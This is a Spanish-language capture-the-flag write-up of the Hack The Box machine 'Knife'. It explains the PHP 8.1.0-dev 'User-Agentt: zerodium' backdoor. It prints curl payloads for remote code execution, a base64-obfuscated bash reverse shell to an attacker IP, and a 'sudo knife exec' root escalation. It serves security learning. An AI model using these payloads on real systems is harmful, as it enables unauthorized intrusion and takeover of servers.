## Resumen ejecutivo

La máquina Knife expone dos servicios: SSH (puerto 22, OpenSSH 8.2p1 sobre Ubuntu) y HTTP (puerto 80, Apache 2.4.41 sobre Ubuntu), que aloja un sitio titulado "Emergent Medical Idea". El vector de acceso inicial se identifica al usar `whatweb` para enumerar las tecnologías del sitio, revelando que el servidor corre **PHP 8.1.0-dev**, una versión de desarrollo comprometida que contiene una puerta trasera crítica introducida en marzo de 2021: al enviar una petición HTTP con la cabecera personalizada `User-Agentt` cuyo valor comienza con la cadena `zerodium`, el servidor evalúa y ejecuta como código PHP todo lo que sigue a esa palabra clave, sin requerir autenticación previa. Explotando esta puerta trasera con `curl` se logra ejecución remota de comandos como el usuario `james`, confirmada con `id` y, posteriormente, utilizada para obtener una reverse shell. En la escalada de privilegios, `sudo -l` revela permiso para ejecutar `/usr/bin/knife` como root; este binario, la herramienta de línea de comandos de Chef Workstation, incorpora un intérprete Ruby capaz de ejecutar código arbitrario mediante su subcomando `exec` y la flag `-E`, un vector de escalada documentado en GTFOBins. Ejecutando `sudo /usr/bin/knife exec -E 'exec "/bin/sh"'` se obtiene una shell con privilegios de root. La dificultad **Fácil** asignada se corresponde con una ejecución remota de código no autenticada a través de una puerta trasera pública y bien documentada, y una escalada de privilegios directa mediante un binario con permisos de `sudo` catalogado en GTFOBins.

| Creador | Nombre de la máquina | Dificultad | Plataforma |
| --- | --- | --- | --- |
| MrKN16H7 | Knife | Fácil | HTB |

## Hosts discovery (descubrimiento de hosts)

![](imagenes/1.png)

## Enumeración

```bash
# Nmap 7.991 scan initiated Sat Dec 26 16:22:42 2026 as: /usr/lib/nmap/nmap -p 22,80 -sCV -sS -Pn -vvv -oN nmap.txt -oX nmap.xml 10.129.105.146
Nmap scan report for 10.129.105.146
Host is up, received user-set (0.23s latency).
Scanned at 2026-12-26 16:22:42 -03 for 14s

PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 63 OpenSSH 8.2p1 Ubuntu 4ubuntu0.2 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 be:54:9c:a3:67:c3:15:c3:64:71:7f:6a:53:4a:4c:21 (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQCjEtN3+WZzlvu54zya9Q+D0d/jwjZT2jYFKwHe0icY7plEWSAqbP+b3ijRL6kv522KEJPHkfXuRwzt5z4CNpyUnqr6nQINn8DU0Iu/UQby+6OiQIleNUCYYaI+1mV0sm4kgmue4oVI1Q3JYOH41efTbGDFHiGSTY1lH3HcAvOFh75dCID0564T078p7ZEIoKRt1l7Yz+GeMZ870Nw13ao0QLPmq2HnpQS34K45zU0lmxIHqiK/IpFJOLfugiQF52Qt6+gX3FOjPgxk8rk81DEwicTrlir2gJiizAOchNPZjbDCnG2UqTapOm292Xg0hCE6H03Ri6GtYs5xVFw/KfGSGb7OJT1jhitbpUxRbyvP+pFy4/8u6Ty91s98bXrCyaEy2lyZh5hm7MN2yRsX+UbrSo98UfMbHkKnePg7/oBhGOOrUb77/DPePGeBF5AT029Xbz90v2iEFfPdcWj8SP/p2Fsn/qdutNQ7cRnNvBVXbNm0CpiNfoHBCBDJ1LR8p8k=
|   256 bf:8a:3f:d4:06:e9:2e:87:4e:c9:7e:ab:22:0e:c0:ee (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBGKC3ouVMPI/5R2Fsr5b0uUQGDrAa6ev8uKKp5x8wdqPXvM1tr4u0GchbVoTX5T/PfJFi9UpeDx/uokU3chqcFc=
|   256 1a:de:a1:cc:37:ce:53:bb:1b:fb:2b:0b:ad:b3:f6:84 (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIJbkxEqMn++HZ2uEvM0lDZy+TB8B8IAeWRBEu3a34YIb
80/tcp open  http    syn-ack ttl 63 Apache httpd 2.4.41 ((Ubuntu))
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-server-header: Apache/2.4.41 (Ubuntu)
|_http-title:  Emergent Medical Idea
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Read data files from: /usr/share/nmap
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Sat Dec 26 16:22:56 2026 -- 1 IP address (1 host up) scanned in 14.15 seconds

```

| Vector | Servicio (Puerto) | Versión                          | Qué permite | Qué intentar                   | Notas |
| ------ | ----------------- | ---------------------------------- | ----------- | -------------------------------- | ----- |
| 1      | ssh (22)          | OpenSSH 8.2p1 Ubuntu 4ubuntu0.2  |             | 14 vulnerabilidades conocidas   |       |
| 2      | http (80)         | Apache httpd 2.4.41              |             |                                   |       |

### HTTP - PHP 8.1.0-dev

Al acceder al sitio, se observa lo siguiente:

![](imagenes/2.png)

La página no cuenta con archivos interesantes más allá de un único archivo `index.php`, el cual no contiene información relevante

Al usar **whatweb** para identificar las tecnologías de la página, se observa que utiliza **`PHP 8.1.0-dev`**

```markdown
http://10.129.105.146:80 [200 OK] Apache[2.4.41], Country[RESERVED][ZZ], HTML5, HTTPServer[Ubuntu Linux][Apache/2.4.41 (Ubuntu)], IP[10.129.105.146], PHP[8.1.0-dev], Script, Title[Emergent Medical Idea], X-Powered-By[PHP/8.1.0-dev]
```

**PHP 8.1.0-dev** es una versión de desarrollo comprometida que contenía una **puerta trasera (backdoor) crítica de ejecución remota de código (RCE)** introducida en marzo de 2021. Funciona interceptando las peticiones HTTP entrantes en busca de una cabecera personalizada y ejecutando como código PHP cualquier cadena que venga después de una palabra clave específica.

1. **Inspección de cabeceras.** El servidor busca la cabecera HTTP personalizada `User-Agentt` (con doble **t** al final para pasar desapercibida frente al estándar `User-Agent`).
2. **Validación del prefijo.** Verifica si el valor de dicha cabecera comienza exactamente con la cadena `zerodium` (en referencia a la empresa de compra de exploits Zerodium).
3. **Evaluación directa.** Si cumple la condición, PHP toma todo el texto que sigue después de `zerodium` y lo pasa directamente a la función interna de C `zend_eval_string()`.
4. **Ejecución de código.** `zend_eval_string()` compila y ejecuta esa cadena como código PHP válido en el servidor, sin necesidad de autenticación previa. 

Si un servidor expone en sus cabeceras de respuesta `X-Powered-By: PHP/8.1.0-dev`, basta con enviar una petición HTTP simple incluyendo la cabecera maliciosa para ejecutar comandos del sistema operativo mediante funciones de PHP como `system()`:

```http
GET / HTTP/1.1
Host: objetivo.local
User-Agentt: zerodiumsystem('id');
```

## Explotación

Para replicar lo anteriormente mencionado desde la terminal, utilicé el siguiente comando:

```bash
❯ curl -i http://$ip -H "User-Agentt: zerodiumsystem('id');"             

HTTP/1.1 200 OK
Date: Sat, 26 Dec 2026 21:01:48 GMT
Server: Apache/2.4.41 (Ubuntu)
X-Powered-By: PHP/8.1.0-dev
Vary: Accept-Encoding
Transfer-Encoding: chunked
Content-Type: text/html; charset=UTF-8

uid=1000(james) gid=1000(james) groups=1000(james)
```

De esta forma es como conseguimos un **RCE**

## Post Explotación

Para poder navegar de forma más cómoda, decidí enviarme una **reverse shell**; para eso usé el siguiente comando:

```bash
❯ curl -i http://$ip -H "User-Agentt: zerodiumsystem('echo YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4xMC4xNC4yNy80NDQ0IDA+JjE=|base64 -d|bash');"
```

```
james@knife:/$ whoami; hostname -I
james
10.129.105.146 
```

## Escalada de privilegios

Al ejecutar un `sudo -l` podemos ver que tenemos permiso de ejecutar `/usr/bin/knife` como root.

Si buscamos qué es este binario, vemos que `knife` es la herramienta de línea de comandos de **Chef Workstation**, usada normalmente para gestionar nodos, cookbooks y configuraciones de infraestructura. Al tratarse de un intérprete Ruby con capacidad de ejecutar código arbitrario, es un binario perfecto para escalar privilegios cuando se tiene permiso de `sudo` sobre él — está incluso catalogado en [GTFOBins](https://gtfobins.github.io/gtfobins/knife/) precisamente por este motivo.

`knife` incluye el subcomando `exec`, que permite ejecutar código Ruby arbitrario directamente desde la terminal mediante la flag `-E`. Como lo estamos invocando con `sudo`, ese código se ejecuta con privilegios de root:

```bash
sudo /usr/bin/knife exec -E 'exec "/bin/sh"'
```

Tras ejecutar el comando, obtenemos una shell con privilegios de root:

```bash
# whoami; hostname -I; id
root
10.129.105.146 dead:beef::a0de:adff:fef6:c2e 
uid=0(root) gid=0(root) groups=0(root)
```
